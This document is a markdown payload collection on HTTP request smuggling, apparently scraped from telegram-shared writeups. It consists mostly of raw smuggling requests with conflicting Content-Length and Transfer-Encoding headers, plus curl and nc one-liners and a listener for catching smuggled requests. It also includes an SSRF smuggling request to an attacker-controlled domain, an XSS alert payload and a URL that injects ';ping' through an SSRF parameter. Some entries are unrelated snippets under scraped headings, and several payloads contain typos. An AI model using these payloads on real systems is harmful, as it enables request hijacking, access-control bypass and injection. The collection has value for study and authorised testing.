# Payloads — request-smuggling

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
// SSRF via Request Smuggling:
Explore SSRF vulnerabilities through HTTP request smuggling.
POST /path HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked
0
GET / HTTP/1.1
Host: attacker-controlled-domain.com
```

## 2. 2001873
- Source: `telegram writeups (verbatim excerpts)`

```
const http = require("http");

http
  .createServer((request, response) => {
    let body = [];
    request
      .on("error", (err) => {
        response.end("Request Error: " + err);
      })
      .on("data", (chunk) => {
        body.push(chunk);
      })
      .on("end", () => {
        body = Buffer.concat(body).toString();

        // log the body to stdout to catch the smuggled request
        console.log("Response");
        console.log(request.headers);
        console.log(body);
        console.log("---");

        response.on("error", (err) => {
          // log the body to stdout to catch the smuggled request
          response.end("Response Error: " + err);
        });

        response.end(
          "Body length: " + body.length.toString() + " Body: " + body
        );
      });
  })
  .listen(5000);
```

## 3. 2001873
- Source: `telegram writeups (verbatim excerpts)`

```
printf "POST / HTTP/1.1\r\n"\
             "Host: localhost:5000\r\n"\
             "X-Abc:\rxTransfer-Encoding: chunked\r\n"\
             "\r\n"\
             "1\r\n"\
             "A\r\n"\
             "0\r\n"\
             "\r\n" | nc localhost 5000
```

## 4. Why GTA 5 Was a Hacker’s Playground — And The Exact Security Architecture GTA 6 Needs - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
#!/usr/bin/env python3
"""
p2p_mesh_sniffer.py - Educational Demonstration
Simulates how unencrypted Peer-to-Peer gaming mesh traffic exposes
peer public IP addresses and unauthenticated game telemetry.
"""
import socket
import struct
import sys
def parse_p2p_packet(raw_data: bytes, addr: tuple):
    """
    Simulates parsing of a generic P2P game packet.
    Packet Header Layout:
    [0:4]   Magic Header (e.g., 0x52414745 'RAGE')
    [4:6]   Sequence Number (uint16)
    [6:8]   Packet Type (uint16)
    [8:16]  Player RID / User Identifier (uint64)
    [16:]   Payload Data
    """
    if len(raw_data) < 16:
        return
    magic = raw_data[:4]
    seq_num, pkt_type, rid = struct.unpack("!HHQ", raw_data[4:16])
    payload = raw_data[16:]
    print(f"[+] INCOMING PEER PACKET DETECTED")
    print(f"    ├─ Source IP:Port  : {addr[0]}:{addr[1]}")
    print(f"    ├─ Sequence Number : {seq_num}")
    print(f"    ├─ Packet Type ID  : 0x{pkt_type:04X}")
    print(f"    ├─ Player RID Hash : {rid}")
    print(f"    └─ Payload Bytes   : {len(payload)} bytes -> {payload[:16].hex()}...")
def start_simulated_peer_listener(bind_host="127.0.0.1", bind_port=6672):
    print(f"[*] Binding simulated P2P listener to UDP {bind_host}:{bind_port}...")
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((bind_host, bind_port))
    try:
        while True:
            data, addr = sock.recvfrom(2048)
            parse_p2p_packet(data, addr)
    except KeyboardInterrupt:
        print("\n[*] Listener terminated by user.")
    finally:
        sock.close()
if __name__ == "__main__":
    start_simulated_peer_listener()
```

## 5. Why GTA 5 Was a Hacker’s Playground — And The Exact Security Architecture GTA 6 Needs - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
======================================================================
SecurityCipher: Authoritative Server Simulation & Packet Defense Engine
======================================================================
[SERVER] Registered player 'Player01' with secure session.
[TEST 1] Legitimate signed movement packet...
  [✓] Result: ACCEPTED
  [✓] Player State: {'x': 0.234375, 'y': 0.0, 'speed': 0.0, 'health': 100, 'wallet': 500, 'last_tick': 0}
[TEST 2] Tampered packet payload (Attacker alters inputs in transit)...
[-] [INTEGRITY VIOLATION] Invalid HMAC from Player01. Packet forged!
  [✓] Result: REJECTED
[TEST 3] Replay attack (Attacker resends legitimate packet)...
[-] [REPLAY ATTACK] Duplicate nonce 1001 from Player01. Dropped!
  [✓] Result: REJECTED
```

## 6. - **Author/Published (RSS):** cyber security / Sat, 12 Sep 2026 18:28:16 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
fetch('https://target.com/', {
  method: 'POST',
  headers: {
    'Content-Length': '4'
  },
  body: 'X' + ' '
});
```

## 7. Apache Serverində Gözəgörünməz Hücum: Request Smuggling və Ziddiyyətli Başlıqların Gücü
- Source: `telegram writeups (verbatim excerpts)`

```
curl -v -X POST http://[REDACTED_IP] \
  -H "Content-Length: 6" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'0\r\n\r\nGET /nonexistentpage HTTP/1.1\r\nHost: [REDACTED_IP]\r\n\r\n'
```

## 8. HTTP Request Smuggling : Conceito,técnicas e ferramentas para a realização do ataque de contrabando de requisições HTTP na prática
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: exemplo.com 
Content-Length: 13
Transfer-Encoding: chunked
Transfer-Encoding: cow
```

## 9. HTTP Request Smuggling : Conceito,técnicas e ferramentas para a realização do ataque de contrabando de requisições HTTP na prática
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
 Host: exemplo.com
 Content-Lenght: 13
 Transfer-Encoding: chuncked
 
 0
 PEDIDO MALICIOSO
```

## 10. HTTP Request Smuggling : Conceito,técnicas e ferramentas para a realização do ataque de contrabando de requisições HTTP na prática
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: exemplo.com
Content-Length: 3
Transfer-Encoding: chunked
 
8
PEDIDO MALICIOSO
0
```

## 11. **Subscribed to:** [https://medium.com/@kerstan](/@kerstan)
- Source: `telegram writeups (verbatim excerpts)`

```
:method - The request method
:path - The request path. Note that this includes the query string
:authority - The Host header, roughly
:scheme - The request scheme, typically 'http' or 'https'
:status - The response status code - not used in requests
```

## 12. HTTP Request Smuggling: WWWWWH?
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: cyberseccafe.com
Transfer-Encoding: chunked
Content-Length: 4
1
F
X
```

## 13. HTTP Request Smuggling: WWWWWH?
- Source: `telegram writeups (verbatim excerpts)`

```
POST /search HTTP/1.1
Host: cyberseccafe.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 50
Transfer-Encoding: chunked
ff
q=smuggler&z=
0
GET /404 HTTP/1.1
Foo: z
```

## 14. HTTP Request Smuggling: WWWWWH?
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: cyberseccafe.com
Transfer-Encoding: chunked
Content-Length: 6
0
X
```

## 15. HTTP Request Smuggling: WWWWWH?
- Source: `telegram writeups (verbatim excerpts)`

```
POST /feature HTTP/1.1
Host: cyberseccafe.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
8f
GET /404 HTTP/1.1
Host: cyberseccafe.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 130
z=
0
```

## 16. what is http request smuggling 7ab91748c6db
- Source: `telegram writeups (verbatim excerpts)`

```
POST /search HTTP/1.1
Host: normal-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 11
q=smuggling
```

## 17. what is http request smuggling 7ab91748c6db
- Source: `telegram writeups (verbatim excerpts)`

```
POST /search HTTP/1.1
Host: normal-website.com
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked
b
q=smuggling
0
```

## 18. what is http request smuggling 7ab91748c6db
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked
0
SMUGGLED
```

## 19. what is http request smuggling 7ab91748c6db
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked
8
SMUGGLED
0
```

## 20. Lab
- Source: `telegram writeups (verbatim excerpts)`

```
POST /sso/api/check-email/ HTTP/1.1
Host: xyz.com
Content-Length: 5
hello
```

## 21. Lab
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: xyz.com
Transfer-Encoding: chunked
5
hello
0
```

## 22. Lab
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: ...
Content-Type: application/x-www-form-urlencoded
Content-Length: 42
Transfer-Encoding: chunked
0
```

## 23. Lab
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/1.1
Host: ...
```

## 24. Lab
- Source: `telegram writeups (verbatim excerpts)`

```
GET /notfound HTTP/1.1
X-ANYTHING: X
GET / HTTP/1.1
Host: …
```

## 25. How Bug Bounty Hunters Find Complex Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api HTTP/1.1 
Host: website.com 
Transfer-Encoding: chunked  
4 
data
0
```

## 26. How Bug Bounty Hunters Find Complex Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1 
Host: website.com 
Content-length: 58 
Transfer Encoding: chunked  
0
POST /search HTTP/1.1 
Host: website.com
search=exploit
```

## 27. How Bug Bounty Hunters Find Complex Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
HMACSHA256(   
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  your-256-bit-secret)
```

## 28. How Bug Bounty Hunters Find Complex Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
https://vulnerable.com/comment?message=<script>alert(1)</script>
<p>Comment: <script>alert(1)</script></p>
```

## 29. How Bug Bounty Hunters Find Complex Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
GET /product/stock/?url=http://api.stockwebsite.com HTTP/1.1
Host: vulnerable.com
```

## 30. How Bug Bounty Hunters Find Complex Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
GET /product/stock/?url=http://api.stockwebsite.com HTTP/1.1
Host: vulnerable.com
```

## 31. How Bug Bounty Hunters Find Complex Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
GET /product/stock/?url=http://vulnerable.com/delete?filename=document.txt;ping 8.8.8.8 HTTP/1.1
Host: vulnerable.com
```
